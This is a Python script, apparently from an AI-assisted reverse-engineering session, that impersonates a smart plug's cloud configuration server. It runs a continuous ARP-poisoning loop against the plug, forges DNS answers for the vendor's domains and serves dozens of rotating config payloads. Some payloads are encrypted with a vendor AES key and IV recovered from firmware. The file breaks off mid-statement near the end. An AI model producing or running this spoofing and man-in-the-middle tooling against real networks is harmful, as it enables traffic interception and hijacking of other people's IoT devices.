#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
假服务器 configinfonew v2 —— 用 App 字节码实证的「真实配置格式」重造响应
==========================================================================
用户质疑「真的没有配置文件吗 / 真的不能让他认识这个配置文件吗」后建立。

v1（假服务器_configinfonew系统穷举.py）的四类真实盲区，本脚本逐一补上：

  [盲区1·字段名]  v1 的 C1-C20 全在猜通用 JSON。本轮从 App 字节码还原出平台
      真实配置 schema（ABSimpleConfig.configIpAndPortResult() 解析 serverProduct.php）：
          {"error":"", "ip":"...", "port":"...", "domain":"..."}
      error 必须存在且为空串（否则报 "203 从云端取得指派信息失败"）；
      ip/port/domain 全是 optString（port 是字符串不是数字）。
      v1 最接近的 C14 是 {"ip":"<HOST_IP>","port":9527} —— 缺 error、缺 domain、port 类型错。
  [盲区2·致命实现缺陷]  v1 的 handle() 每轮回完包 `finally: c.close()` 强制断连，
      连 C20 写着 keep-alive 都名存实亡 → 设备从没机会在同一连接发第二个请求。
      v2 增加 keep_open：回包后持续读设备后续数据并记录。
  [盲区3·响应形态]  v1 全是明文 JSON/文本。v2 补：application/octet-stream +
      与 setRoute TLV 同构的二进制配置体、{"Response":{...}}、ReturnCode 外层码+
      内嵌 JSON 字符串、纯文本 key=value / ip:port:domain、带 Server/Date/Sign 头。
  [盲区4·sign 用法]  v1 的 C19 用 64 个 0 占位（且长度错，真实 sign 是 96 hex）。
      v2 补：回显设备自己的 96hex sign（body / header / Set-Cookie 三种位置）。

安全约束（沿用 v1）：全程只读，只回「配置响应体」，候选均为中性配置值，
不含任何 switch/on/off 命令字段；单播 ARP 只骗插座一台；finally 还原网关与转发。
本脚本不负责下发开关指令。

用法（管理员 PowerShell，anaconda python —— python3(3.13) 未装 scapy）：
  E:\\programdata\\anaconda3\\python.exe 假服务器_configinfonew_v2_真实配置格式.py --list
  E:\\programdata\\anaconda3\\python.exe 假服务器_configinfonew_v2_真实配置格式.py --selftest
  E:\\programdata\\anaconda3\\python.exe 假服务器_configinfonew_v2_真实配置格式.py --minutes 10 --rotate-sec 22
  E:\\programdata\\anaconda3\\python.exe 假服务器_configinfonew_v2_真实配置格式.py --only D1,E1 --minutes 3
"""
import argparse, datetime, json, os, re, socket, struct, subprocess, sys, threading, time, traceback

from scapy.all import (Ether, ARP, IP, UDP, TCP, Raw, DNS, DNSQR, DNSRR,
                       sendp, sniff, conf, get_if_list)

HERE = os.path.dirname(os.path.abspath(__file__))
PLUG_IP = "<PLUG_IP_1>"
PLUG_MAC = "<PLUG_MAC_1>"
GW_IP = "<LAN_IP>"
GW_MAC = "00:bb:1c:61:fc:d8"
LOCAL_IP = "<HOST_IP>"
LOCAL_MAC = "4c:1d:96:6e:1c:84"
IFINDEX = 19
TARGET_DOMAINS = ("smartplug.sgcall.cn", "zdsh.sgcall.cn",
                  "www.zdsh.sgcall.cn", "gdt.a-box.com.cn", "a-box.com.cn", "sgcall.cn")
COMPANION_PORTS = (9193, 9527, 1883, 8080, 8888, 10000, 7193)
DEV_ID = "<PLUG_MAC_1>"
SID = "13773901043"

# 与 setRoute 帧完全同构的 55B TLV（指向本机 7193）——App 实证发给设备的「配置」
SETROUTE_TLV = bytes.fromhex(
    "000405c0a803ec0102031c1902120c41343a33333a44313a30313a34383a3436"
    "03050c55534552040e0c3139322e3136382e332e323336")


def J(o):
    return json.dumps(o, separators=(",", ":"))


def cfg(ip=LOCAL_IP, port="7193", domain=LOCAL_IP, error=""):
    """平台真实 schema：JSONObject{error, ip, port, domain}，全为字符串。"""
    return J({"error": error, "ip": ip, "port": port, "domain": domain})


def C(cid, tag, body, **kw):
    d = dict(id=cid, tag=tag, status=kw.pop("status", 200),
             ctype=kw.pop("ctype", "application/json"),
             conn=kw.pop("conn", "close"),
             body=body, keep_open=kw.pop("keep_open", False),
             headers=kw.pop("headers", {}), http11=kw.pop("http11", False),
             # ★ 11-13 新增响应形态：raw=完全裸 body（零 HTTP 头）/ minimal=只有状态行
             raw=kw.pop("raw", False), minimal=kw.pop("minimal", False),
             lf_only=kw.pop("lf_only", False))
    d.update(kw)
    return d


# ===================== v2 候选矩阵 =====================
CANDIDATES = [
    # ---- D 组：平台真实配置 schema（App 字节码实证） ----
    C("D1", "真实schema ip/port/domain->7193", cfg()),
    C("D2", "真实schema ->9527", cfg(port="9527")),
    C("D3", "真实schema ->7788", cfg(port="7788")),
    C("D4", "真实schema 保留原域名", cfg(domain="zdsh.sgcall.cn")),
    C("D5", "真实schema port为数字", J({"error": "", "ip": LOCAL_IP, "port": 7193, "domain": LOCAL_IP})),
    C("D6", "无error字段", J({"ip": LOCAL_IP, "port": "7193", "domain": LOCAL_IP})),
    C("D7", "纯文本 key=value", "error=&ip=%s&port=7193&domain=%s" % (LOCAL_IP, LOCAL_IP),
      ctype="text/plain"),
    C("D8", "真实schema + 回显sign(body)", J({"error": "", "ip": LOCAL_IP,
                                            "port": "7193", "domain": LOCAL_IP,
                                            "sign": "{sign}"})),
    C("D9", "真实schema + 回显devID/sID", J({"error": "", "ip": LOCAL_IP,
                                            "port": "7193", "domain": LOCAL_IP,
                                            "devID": DEV_ID, "sID": SID})),
    # ---- E 组：修掉「回完包强制断连」（v1 从未给过机会） ----
    C("E1", "真实schema + 保持连接不断", cfg(), keep_open=True, conn="keep-alive"),
    C("E2", "真实schema + HTTP/1.1 + 保持连接", cfg(), keep_open=True,
      conn="keep-alive", http11=True),
    C("E3", "200 空body + 保持连接", "", keep_open=True, conn="keep-alive",
      ctype="text/plain"),
    C("E4", "204 + 保持连接", "", status=204, keep_open=True,
      conn="keep-alive", ctype="text/plain"),
    C("E5", "200 {} + 保持连接(对照)", "{}", keep_open=True, conn="keep-alive"),
    # ---- F 组：响应形态（v1 全是明文 JSON/文本） ----
    C("F1", "octet-stream + setRoute TLV(55B)", SETROUTE_TLV,
      ctype="application/octet-stream"),
    C("F2", "octet-stream + TLV + 保持连接", SETROUTE_TLV,
      ctype="application/octet-stream", keep_open=True, conn="keep-alive"),
    C("F3", "Response 包装", J({"Response": {"error": "", "ip": LOCAL_IP,
                                             "port": "7193", "domain": LOCAL_IP}})),
    C("F4", "ReturnCode 外层码+内嵌JSON字符串", J({"returnFlag": "0",
                                                "returnMsg": cfg()})),
    C("F5", "code:0 + data真实schema", J({"code": 0, "data": {"error": "",
                                                              "ip": LOCAL_IP,
                                                              "port": "7193",
                                                              "domain": LOCAL_IP}})),
    C("F6", "纯文本 ip:port:domain", "%s:7193:%s" % (LOCAL_IP, LOCAL_IP),
      ctype="text/plain"),
    C("F7", "带 Server/Date 头 + 真实schema", cfg(),
      headers={"Server": "nginx", "Date": "Tue, 12 Nov 2026 02:00:00 GMT"}),
    # ---- G 组：sign 用法（v1 C19 只有 64 个 0 且长度错） ----
    C("G1", "sign 放在响应头", cfg(), headers={"Sign": "{sign}"}),
    C("G2", "sign 放 Set-Cookie", cfg(),
      headers={"Set-Cookie": "sign={sign}; path=/"}),
    C("G3", "body 只回 96hex sign", "{sign}", ctype="text/plain"),
    # ---- H 组：对照 ----
    C("H1", "200 {} (v1 对照)", "{}"),
    C("H2", "200 OK (v1 对照)", "OK", ctype="text/plain"),
    # ---- I 组 ★ 11-13 新增：响应「形态」盲区（用户质疑「是不是代码错了」）----
    # 依据：设备请求 197B = GET ... HTTP/1.0\r\n\r\n，零 HTTP 头（无 Host/UA/Connection）。
    #       v1 C1–C20 + v2 D–H 共 46 候选全部经 build_resp 加了 4 个响应头，
    #       若固件直接把收包前 N 字节当 body 解析，这 46 个会一起「假失败」。
    C("I1", "★裸body 真实schema（零HTTP头）", cfg(), raw=True),
    C("I2", "★裸body 真实schema + 保持连接", cfg(), raw=True,
      keep_open=True, conn="keep-alive"),
    C("I3", "★裸body 博联公版profile风格", J({"code": 0, "msg": "success",
                                              "profile": {"error": "", "ip": LOCAL_IP,
                                                          "port": "7193",
                                                          "domain": LOCAL_IP}}), raw=True),
    C("I4", "★裸body 博联code/msg风格", J({"code": 0, "msg": "success"}), raw=True),
    C("I5", "★裸body ReturnCode风格", J({"returnFlag": "0", "returnMsg": cfg()}), raw=True),
    C("I6", "★裸body 纯文本 ip:port:domain", "%s:7193:%s" % (LOCAL_IP, LOCAL_IP),
      ctype="text/plain", raw=True),
    C("I7", "★裸body setRoute TLV(55B二进制)", SETROUTE_TLV,
      ctype="application/octet-stream", raw=True),
    C("I8", "★只有状态行+body 真实schema", cfg(), minimal=True),
    C("I9", "★只有状态行+body 博联code/msg", J({"code": 0, "msg": "success"}),
      minimal=True),
    C("I10", "★LF-only行尾 状态行+body", cfg(), minimal=True, lf_only=True),
    C("I11", "★裸body 回显96hex sign", "{sign}", ctype="text/plain", raw=True),
    C("I12", "★裸body 带换行结尾 真实schema", cfg() + "\n", raw=True),
]

# ---------------------------------------------------------------- J 组
# ★ 2026-11-13 13:1x 决定性突破：设备请求里的 96hex sign 已被逐字节逆向。
#   sign = AES-128-CBC(key=b"AmazingBOXMEMBER",
#                      iv =00080001010800010307090a050c0503)
#          加密 b"<PLUG_MAC_1>_miot_13773901043"（34B，零填充到 48B）
#   正向复现 == 设备真实 sign（逐字节吻合）。→ 设备与云用 ABox 公版密钥，
#   响应极可能也必须经同一套 AES-CBC 加密；此前 58 个候选全是明文，会一起假失败。
import struct
from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes

ABOX_KEY = b"AmazingBOXMEMBER"
ABOX_IV = bytes.fromhex("00080001010800010307090a050c0503")
SIGN_PLAIN = b"<PLUG_MAC_1>_miot_13773901043"
SIGN_HEX = ("fd6e4beb69c9df249147d138d43faba3d8269639bc825043"
            "aa3790349ee2e25aea9678c37617e4f26338ce1a8a64f73e")
SIGN_BIN = bytes.fromhex(SIGN_HEX)


def abox_enc(pt, iv=ABOX_IV, pad="zero"):
    """与设备 sign 完全同构的 AES-128-CBC 封装（默认零填充）。"""
    if pad == "zero":
        pt = pt + b"\0" * ((-len(pt)) % 16)
    else:
        n = 16 - len(pt) % 16
        pt = pt + bytes([n]) * n
    e = Cipher(algorithms.AES(ABOX_KEY), modes.CBC(iv)).encryptor()
    return e.update(pt) + e.finalize()


assert abox_enc(SIGN_PLAIN) == SIGN_BIN, "sign 正向复现失败，勿跑现场"
SIGN_PLAIN_48 = SIGN_PLAIN + b"\0" * 14


def _build_J():
    js = cfg().encode("utf-8")
    bl = J({"code": 0, "msg": "success",
            "profile": {"error": "", "ip": LOCAL_IP, "port": "7193",
                        "domain": LOCAL_IP}}).encode("utf-8")
    ip = LOCAL_IP.encode()
    enc_js = abox_enc(js)
    OCT = "application/octet-stream"
    return [
        C("J1", "★裸48B sign密文二进制回显(认证回显)", SIGN_BIN,
          raw=True, ctype=OCT),
        C("J2", "★裸48B sign解密后明文(零填充)", SIGN_PLAIN_48,
          raw=True, ctype=OCT),
        C("J3", "★裸 加密 sID_miot_devID", abox_enc(b"13773901043_miot_<PLUG_MAC_1>"),
          raw=True, ctype=OCT),
        C("J4", "★裸 加密 ip_miot_port", abox_enc(ip + b"_miot_7193"),
          raw=True, ctype=OCT),
        C("J5", "★裸 加密 ip_miot_port_miot_domain 三元组",
          abox_enc(ip + b"_miot_7193_miot_" + ip), raw=True, ctype=OCT),
        C("J6", "★裸 加密 真实schema JSON(零填充)", enc_js,
          raw=True, ctype=OCT),
        C("J7", "★裸 加密 真实schema JSON(PKCS7)", abox_enc(js, pad="pkcs7"),
          raw=True, ctype=OCT),
        C("J8", "★裸 加密 博联code/msg/profile", abox_enc(bl),
          raw=True, ctype=OCT),
        C("J9", "裸 加密 OK", abox_enc(b"OK"), raw=True, ctype=OCT),
        C("J10", "裸 加密 devID_miot_sID_miot_OK", abox_enc(SIGN_PLAIN + b"_miot_OK"),
          raw=True, ctype=OCT),
        C("J11", "裸 加密 devID_miot_sID + 0x01成功位", abox_enc(SIGN_PLAIN + b"\x01"),
          raw=True, ctype=OCT),
        C("J12", "HTTP200 + octet-stream + 加密JSON", enc_js, ctype=OCT),
        C("J13", "HTTP200 + octet-stream + 48B sign二进制", SIGN_BIN, ctype=OCT),
        C("J14", "裸 4B长度前缀 + 加密JSON",
          struct.pack(">I", len(enc_js)) + enc_js, raw=True, ctype=OCT),
        C("J15", "裸 加密JSON 零IV", abox_enc(js, iv=b"\0" * 16),
          raw=True, ctype=OCT),
        C("J16", "裸 加密 devID_miot_sID 用sign[:16]作IV",
          abox_enc(SIGN_PLAIN, iv=SIGN_BIN[:16]), raw=True, ctype=OCT),
        C("J17", "裸 密文hex文本(可打印)", enc_js.hex(),
          raw=True, ctype="text/plain"),
    ]


CANDIDATES += _build_J()

# ---------------------------------------------------------------- K 组
# 13:4x 预备：J 组首轮后设备状态改变（不再拉 configinfonew），末次请求落在
# J15（零 IV 加密真实 schema JSON）。CBC 解密只有首块受 IV 影响，故推测设备
# 可能用「零 IV」解响应。K 组把 J 组里用 ASEIV 的候选全部换成零 IV 版本，
# 供设备断电重启后若恢复 6s 轮询时做定点验证（当前设备不拉配置，暂不可跑）。
def _build_K():
    Z = b"\0" * 16
    js = cfg().encode("utf-8")
    ip = LOCAL_IP.encode()
    OCT = "application/octet-stream"
    bl = J({"code": 0, "msg": "success",
            "profile": {"error": "", "ip": LOCAL_IP, "port": "7193",
                        "domain": LOCAL_IP}}).encode("utf-8")
    return [
        C("K1", "零IV 加密 ip_miot_port", abox_enc(ip + b"_miot_7193", iv=Z),
          raw=True, ctype=OCT),
        C("K2", "零IV 加密 ip_miot_port_miot_domain", abox_enc(ip + b"_miot_7193_miot_" + ip, iv=Z),
          raw=True, ctype=OCT),
        C("K3", "零IV 加密 devID_miot_sID", abox_enc(SIGN_PLAIN, iv=Z),
          raw=True, ctype=OCT),
        C("K4", "零IV 加密 sID_miot_devID", abox_enc(b"13773901043_miot_<PLUG_MAC_1>", iv=Z),
          raw=True, ctype=OCT),
        C("K5", "零IV 加密 博联code/msg/profile", abox_enc(bl, iv=Z),
          raw=True, ctype=OCT),
        C("K6", "零IV 加密 OK", abox_enc(b"OK", iv=Z),
          raw=True, ctype=OCT),
        C("K7", "零IV 加密 setRoute TLV(55B)", abox_enc(SETROUTE_TLV, iv=Z),
          raw=True, ctype=OCT),
        C("K8", "零IV 加密 devID_miot_sID_miot_OK", abox_enc(SIGN_PLAIN + b"_miot_OK", iv=Z),
          raw=True, ctype=OCT),
        C("K9", "HTTP200 + octet-stream + 零IV加密JSON", abox_enc(js, iv=Z), ctype=OCT),
        C("K10", "零IV 加密 4B长度前缀+JSON", abox_enc(struct.pack(">I", len(js)) + js, iv=Z),
          raw=True, ctype=OCT),
    ]


CANDIDATES += _build_K()

events, lock, stop = [], threading.Lock(), threading.Event()
STATE = {"idx": 0, "list": list(CANDIDATES), "rotate_sec": 22, "fixed": None,
         "last_switch": 0, "config_req_times": [], "new_ports": set(),
         "new_paths": set(), "companion_hits": [], "second_requests": []}
RTLOG = os.path.join(HERE, "configinfonew_v2_实时.log")


def log(s):
    line = "[%s] %s" % (datetime.datetime.now().strftime("%H:%M:%S"), s)
    with lock:
        events.append(line)
    print(line, flush=True)
    try:
        with open(RTLOG, "a", encoding="utf-8") as f:
            f.write(line + "\n")
    except Exception:
        pass


def resolve_gw_mac():
    try:
        r = subprocess.run(["arp", "-a"], capture_output=True, timeout=10)
        txt = (r.stdout or b"").decode("gbk", "replace")
        m = re.search(re.escape(GW_IP) + r"\s+([0-9a-fA-F]{2}(?:-[0-9a-fA-F]{2}){5})", txt)
        if m:
            return m.group(1).lower().replace("-", ":")
    except Exception:
        pass
    return GW_MAC


def pick_ifindex():
    # ★ 2026-11-13 修复：IFINDEX=19 写死，但 11-13 实测 WLAN 已漂移为 Idx 20，
    #   netsh set interface 19 返回「找不到元素」→ forwarding(True) 失败 →
    #   本机丢弃设备经投毒网关送来的包 → configinfonew 0 请求（09:51 那轮踩过）。
    #   改为运行时从 `netsh interface ipv4 show interfaces` 里按名称取 WLAN 的 Idx。
    try:
        r = subprocess.run(["netsh", "interface", "ipv4", "show", "interfaces"],
                           capture_output=True, timeout=20)
        t = (r.stdout or b"").decode("gbk", "replace")
        for line in t.splitlines():
            p = line.split()
            if len(p) >= 4 and p[0].isdigit() and ("WLAN" in line.upper() or "WI-FI" in line.upper()):
                return int(p[0])
    except Exception as e:
        log("⚠️ 动态取 IFINDEX 失败，回退 %d: %s" % (IFINDEX, e))
    return IFINDEX


def forwarding(on):
    global IFINDEX
    IFINDEX = pick_ifindex()
    val = "enabled" if on else "disabled"
    try:
        ok = subprocess.run(["netsh", "interface", "ipv4", "set", "interface",
                             str(IFINDEX), "forwarding=" + val],
                            capture_output=True, timeout=20).returncode == 0
        log("IP 转发设置: IFINDEX=%d forwarding=%s -> %s" % (IFINDEX, val, "OK" if ok else "失败"))
        return ok
    except Exception as e:
        log("⚠️ 设置 IP 转发失败: %s" % e)
        return False


def current_forwarding():
    try:
        r = subprocess.run(["netsh", "interface", "ipv4", "show", "interface", str(IFINDEX)],
                           capture_output=True, timeout=20)
        t = (r.stdout or b"").decode("gbk", "replace")
        m = re.search(r"Forwarding\s*:\s*(\w+)", t, re.I)
        return "enabled" if (m and m.group(1).lower() == "enabled") else "disabled"
    except Exception:
        return "disabled"


def is_loopback(dev):
    return bool(dev) and "loopback" in str(dev).lower()


def pick_iface():
    # ★ 2026-11-12 修复：Npcap -i2 重建后本机出现 8 个 NPF 设备，其中
    #   "Microsoft Wi-Fi Direct Virtual Adapter" 的 description 也含 "Wi-Fi"，
    #   旧逻辑按 conf.ifaces 遍历顺序可能先命中虚拟网卡 —— ARP 单播应答 / DNS
    #   抢答会全部发到错误网卡，插座收不到，实验必然空跑（26 候选 0 请求）。
    #   改为按本机 IP 精确定位承载 <HOST_IP> 的 WLAN，并返回 scapy 原生
    #   NPF 设备路径（\Device\NPF_{...}），不再返回友好名。
    # ★ 2026-12-26 修复：npcap 驱动 STOPPED 时 scapy 只暴露 \Device\NPF_Loopback，
    #   旧 fallback 会选中它 → ARP 发送失败 (3) + 抓包异常，1 秒空跑还被误判成
    #   「设备不请求」。现硬禁 Loopback，找不到真实网卡直接返回 None 由 main 拦截。
    try:
        for dev, ni in conf.ifaces.items():
            if is_loopback(dev):
                continue
            if str(getattr(ni, "ip", "") or "") == LOCAL_IP:
                return dev
    except Exception:
        pass
    try:
        for dev, ni in conf.ifaces.items():
            if is_loopback(dev):
                continue
            desc = "%s %s" % (getattr(ni, "description", "") or "", getattr(ni, "name", "") or "")
            if "AX200" in desc or "WLAN" in desc:
                return dev
    except Exception:
        pass
    try:
        for dev in get_if_list():
            if not is_loopback(dev):
                return dev
    except Exception:
        pass
    return None


def poison_loop(iface, gw_mac):
    pkt = (Ether(dst=PLUG_MAC, src=LOCAL_MAC) /
           ARP(op=2, psrc=GW_IP, pdst=PLUG_IP, hwsrc=LOCAL_MAC, hwdst=PLUG_MAC))
    n = 0
    while not stop.is_set():
        try:
            sendp(pkt, iface=iface, verbose=False)
            n += 1
            if n == 1 or n % 15 == 0:
                log("已发单播 ARP 应答 %d 次（仅 dst=%s）" % (n, PLUG_MAC))
        except Exception as e:
            log("⚠️ ARP 发送失败: %s" % e)
            break
        stop.wait(2.0)


def restore(iface, gw_mac):
    try:
        sendp(Ether(dst=PLUG_MAC, src=gw_mac) /
              ARP(op=2, psrc=GW_IP, pdst=PLUG_IP, hwsrc=gw_mac, hwdst=PLUG_MAC),
              iface=iface, count=5, inter=0.2, verbose=False)
        log("✅ 已发 5 个恢复 ARP（真网关 %s）" % gw_mac)
    except Exception as e:
        log("⚠️ 恢复 ARP 失败: %s" % e)


def current_cand():
    if STATE["fixed"] is not None:
        return STATE["fixed"]
    return STATE["list"][STATE["idx"] % len(STATE["list"])]


def render(body, sign):
    """body 支持 {sign} 占位；str -> utf-8 bytes，bytes 原样。"""
    if isinstance(body, bytes):
        return body
    return body.replace("{sign}", sign).encode("utf-8")


def build_resp(cand, body_b, sign):
    ver = "HTTP/1.1" if cand.get("http11") else "HTTP/1.0"
    reason = "No Content" if cand["status"] == 204 else "OK"
    # ★ 11-13 新增：设备 197B 请求是「零 HTTP 头」的极简 HTTP/1.0 客户端，
    #   它的解析器有可能直接把收到的前 N 字节当 body 解析、完全不跳过响应头。
    #   v1 C1–C20 与 v2 D–H 共 46 个候选全部经本函数加了 4 个响应头 →
    #   「裸 body / 只有状态行 / LF-only 行尾」是从未被验证过的形态盲区。
    if cand.get("raw"):
        return body_b
    if cand.get("minimal"):
        line = "%s %d %s" % (ver, cand["status"], reason)
        sep = "\n" if cand.get("lf_only") else "\r\n"
        return (line + sep + sep).encode("utf-8") + body_b
    hdrs = ["%s %d %s" % (ver, cand["status"], reason)]
    if cand["status"] != 204:
        hdrs.append("Content-Type: %s" % cand["ctype"])
        hdrs.append("Content-Length: %d" % len(body_b))
    hdrs.append("Connection: %s" % cand["conn"])
    for k, v in cand.get("headers", {}).items():
        hdrs.append("%s: %s" % (k, v.replace("{sign}", sign)))
    return ("\r\n".join(hdrs) + "\r\n\r\n").encode("utf-8") + body_b


def handle(c, addr):
    """★ v2 关键：回包后按 keep_open 继续读设备后续数据，不强制断连。"""
    c.settimeout(2.0)
    try:
        data = b""
        while len(data) < 4096:
            try:
                d = c.recv(4096)
            except (socket.timeout, OSError):
                break
            if not d:
                break
            data += d
            if b"\r\n\r\n" in data and len(data) > 180:
                break
        if not data:
            return
        cand = current_cand()
        STATE["config_req_times"].append(time.time())
        m = re.search(rb"sign=([0-9a-fA-F]+)", data)
        sign = m.group(1).decode("ascii") if m else "0" * 96
        try:
            reqline = data.split(b"\r\n")[0].decode("utf-8", "replace")
        except Exception:
            reqline = data[:60].decode("utf-8", "replace")
        log("★★★ configinfonew <- %s | 候选 %s %s | sign=%s..." %
            (addr[0], cand["id"], cand["tag"], sign[:16]))
        body_b = render(cand["body"], sign)
        try:
            c.sendall(build_resp(cand, body_b, sign))
            log("     -> 回 %d/%s (%dB, keep_open=%s): %r" %
                (cand["status"], cand["ctype"], len(body_b),
                 cand["keep_open"], body_b[:100]))
        except Exception as e:
            log("     ⚠️ 回包失败: %s" % e)
            return
        if not cand["keep_open"]:
            return
        # 保持连接：持续读，捕捉 v1 从没机会看到的「同连接第二请求」
        c.settimeout(1.5)
        deadline = time.time() + 20
        while time.time() < deadline and not stop.is_set():
            try:
                d = c.recv(4096)
            except socket.timeout:
                continue
            except OSError:
                break
            if not d:
                break
            with lock:
                STATE["second_requests"].append((cand["id"], d[:200]))
            log("    ★★★ 同连接后续数据(候选 %s) len=%d hex=%s ascii=%r" %
                (cand["id"], len(d), d[:80].hex(), d[:120]))
            if b"GET " in d or b"POST " in d:
                try:
                    p = d.split(b" ")[1].decode("utf-8", "ignore")
                    if p not in STATE["new_paths"]:
                        STATE["new_paths"].add(p)
                        log("    ★★★ 设备在同连接请求新路径: %s" % p)
                except Exception:
                    pass
    finally:
        try:
            c.close()
        except Exception:
            pass


def start_7788():
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    try:
        s.bind(("0.0.0.0", 7788))
        s.listen(16)
        s.settimeout(1.0)
        log("✅ 7788 假服务器监听 0.0.0.0")
    except Exception as e:
        log("⚠️ 7788 监听失败: %s" % e)
        return

    def loop():
        while not stop.is_set():
            try:
                c, a = s.accept()
            except (socket.timeout, OSError):
                continue
            threading.Thread(target=handle, args=(c, a), daemon=True).start()
    threading.Thread(target=loop, daemon=True).start()


def start_companion():
    for p in COMPANION_PORTS:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            s.bind(("0.0.0.0", p))
            s.listen(8)
            s.settimeout(1.0)

            def loop(s, p):
                while not stop.is_set():
                    try:
                        c, addr = s.accept()
                    except (socket.timeout, OSError):
                        continue
                    if addr[0] == PLUG_IP:
                        with lock:
                            STATE["companion_hits"].append((p, time.time()))
                        log("★设备连到伴随端口 %d" % p)
                    try:
                        c.close()
                    except Exception:
                        pass
            threading.Thread(target=loop, args=(s, p), daemon=True).start()
        except Exception as e:
            log("⚠️ 伴随端口 %d 监听失败: %s" % (p, e))


def rotate_daemon():
    last_idx = -1
    while not stop.is_set():
        time.sleep(1.0)
        if STATE["fixed"] is not None:
            continue
        now = time.time()
        if now - STATE["last_switch"] >= STATE["rotate_sec"]:
            STATE["idx"] += 1
            STATE["last_switch"] = now
            c = STATE["list"][STATE["idx"] % len(STATE["list"])]
            log("⟳ 轮换候选 -> %s %s" % (c["id"], c["tag"]))
        if STATE["config_req_times"]:
            gap = now - STATE["config_req_times"][-1]
            if gap > 15 and last_idx != STATE["idx"]:
                prev = STATE["list"][(STATE["idx"] - 1) % len(STATE["list"])]
                log("★行为变化：候选 %s %s 后设备停止 6s 重连（可能配置被接受）" %
                    (prev["id"], prev["tag"]))
                last_idx = STATE["idx"]


def on_pkt(pkt):
    if not pkt.haslayer(IP):
        return
    ip = pkt[IP]
    if ip.src != PLUG_IP and ip.dst != PLUG_IP:
        return
    if pkt.haslayer(DNS):
        dns = pkt[DNS]
        try:
            if dns.qr == 0 and pkt.haslayer(DNSQR):
                q = pkt[DNSQR].qname.decode("utf-8", "ignore").rstrip(".")
                if q and any(d in q.lower() for d in TARGET_DOMAINS) and ip.src == PLUG_IP:
                    resp = (Ether(dst=PLUG_MAC, src=LOCAL_MAC) /
                            IP(src=ip.dst, dst=ip.src) /
                            UDP(sport=pkt[UDP].dport, dport=pkt[UDP].sport) /
                            DNS(id=dns.id, qr=1, aa=1, qd=dns.qd,
                                an=DNSRR(rrname=pkt[DNSQR].qname, type="A",
                                         ttl=60, rdata=LOCAL_IP)))
                    sendp(resp, iface=IFACE, verbose=False)
                    log("  ★DNS 抢答 %s -> %s" % (q, LOCAL_IP))
        except Exception as e:
            log("  DNS 异常: %s" % e)
        return
    if pkt.haslayer(TCP):
        dport, flags = pkt[TCP].dport, str(pkt[TCP].flags)
        if ip.src == PLUG_IP and dport not in (53, 7788) and dport not in COMPANION_PORTS and flags == "S":
            STATE["new_ports"].add(dport)
            log("★设备发起新连接 dport=%d" % dport)
        if pkt.haslayer(Raw):
            payload = bytes(pkt[Raw].load)
            if b"GET " in payload and b"/web/configinfonew" not in payload:
                p = payload.split(b" ")[1].decode("utf-8", "ignore")
                if p not in STATE["new_paths"]:
                    STATE["new_paths"].add(p)
                    log("★设备请求新路径: %s" % p)


IFACE = None


def main():
    global IFACE, PLUG_IP, PLUG_MAC
    ap = argparse.ArgumentParser()
    ap.add_argument("--minutes", type=int, default=10)
    ap.add_argument("--rotate-sec", type=int, default=22)
    ap.add_argument("--only", default="")
    ap.add_argument("--list", action="store_true")
    ap.add_argument("--selftest", action="store_true")
    ap.add_argument("--plug-ip", default="<PLUG_IP_1>", help="目标插座 IP（按 MAC 现场定位，勿写死）")
    ap.add_argument("--plug-mac", default="<PLUG_MAC_1>", help="目标插座 MAC")
    args = ap.parse_args()
    PLUG_IP = args.plug_ip
    PLUG_MAC = args.plug_mac.lower().replace("-", ":")

    if args.list:
        print("候选矩阵（%d 个，均不含开关指令）：" % len(CANDIDATES))
        for c in CANDIDATES:
            b = c["body"] if isinstance(c["body"], str) else "<%dB 二进制>" % len(c["body"])
            print("  %-3s %-38s [%d %s keep=%s] %s" %
                  (c["id"], c["tag"], c["status"], c["ctype"], c["keep_open"], b[:90]))
        return 0

    try:
        open(RTLOG, "w", encoding="utf-8").close()
    except Exception:
        pass
    log("=" * 78)
    log(" 假服务器 configinfonew v2（真实配置格式 + 修掉强制断连）")
    log("=" * 78)
    IFACE = pick_iface()
    if not IFACE or is_loopback(IFACE):
        log("❌ 未找到承载 %s 的真实 Npcap 网卡（当前只看到 %s）" % (LOCAL_IP, IFACE))
        log("   → 管理员 PowerShell 执行: & \"C:\\Program Files\\Npcap\\NPFInstall.exe\" -i2")
        log("   → 再跑 --selftest，确认出现 \\Device\\NPF_{GUID} 后再正式运行")
        return 1
    if args.selftest:
        log("=== SELFTEST：Npcap/scapy 二层收发（不投毒、不改转发）===")
        try:
            pkts = sniff(iface=IFACE, timeout=2, store=True, count=3)
            log("✅ 被动抓包 2s -> %d 包，接口=%s" % (len(pkts), IFACE))
        except Exception as e:
            log("❌ sniff 失败: %s" % e)
            return 1
        return 0

    lst = list(CANDIDATES)
    if args.only:
        ids = [x.strip().upper() for x in args.only.split(",") if x.strip()]
        lst = [c for c in CANDIDATES if c["id"] in ids]
        if not lst:
            print("❌ --only 无匹配候选")
            return 1
    STATE["list"] = lst
    STATE["rotate_sec"] = args.rotate_sec
    STATE["last_switch"] = time.time()
    log("本轮候选(%d): %s" % (len(lst), [c["id"] for c in lst]))

    start_7788()
    start_companion()
    threading.Thread(target=rotate_daemon, daemon=True).start()

    gw_mac = resolve_gw_mac()
    log("真网关 MAC=%s | 接口=%s | 本机 %s/%s" % (gw_mac, IFACE, LOCAL_IP, LOCAL_MAC))
    orig_fwd = current_forwarding()
    if not forwarding(True):
        log("⚠️ 无法开 IP 转发，继续（本次测试不需要转发）")

    t = threading.Thread(target=poison_loop, args=(IFACE, gw_mac), daemon=True)
    t.start()
    time.sleep(1.0)
    log(">>> 抓包 %d 分钟，DNS 抢答+7788+伴随端口 已开，候选轮询中..." % args.minutes)
    try:
        sniff(iface=IFACE, filter="host %s" % PLUG_IP, prn=on_pkt,
              store=False, timeout=args.minutes * 60)
    except Exception as e:
        log("⚠️ 抓包异常: %s" % e)
    finally:
        log("<<< 结束，开始恢复")
        stop.set()
        t.join(timeout=3)
        restore(IFACE, gw_mac)
        forwarding(orig_fwd == "enabled")
        report = [
            "=" * 78,
            " configinfonew v2 报告 %s" % datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
            "=" * 78,
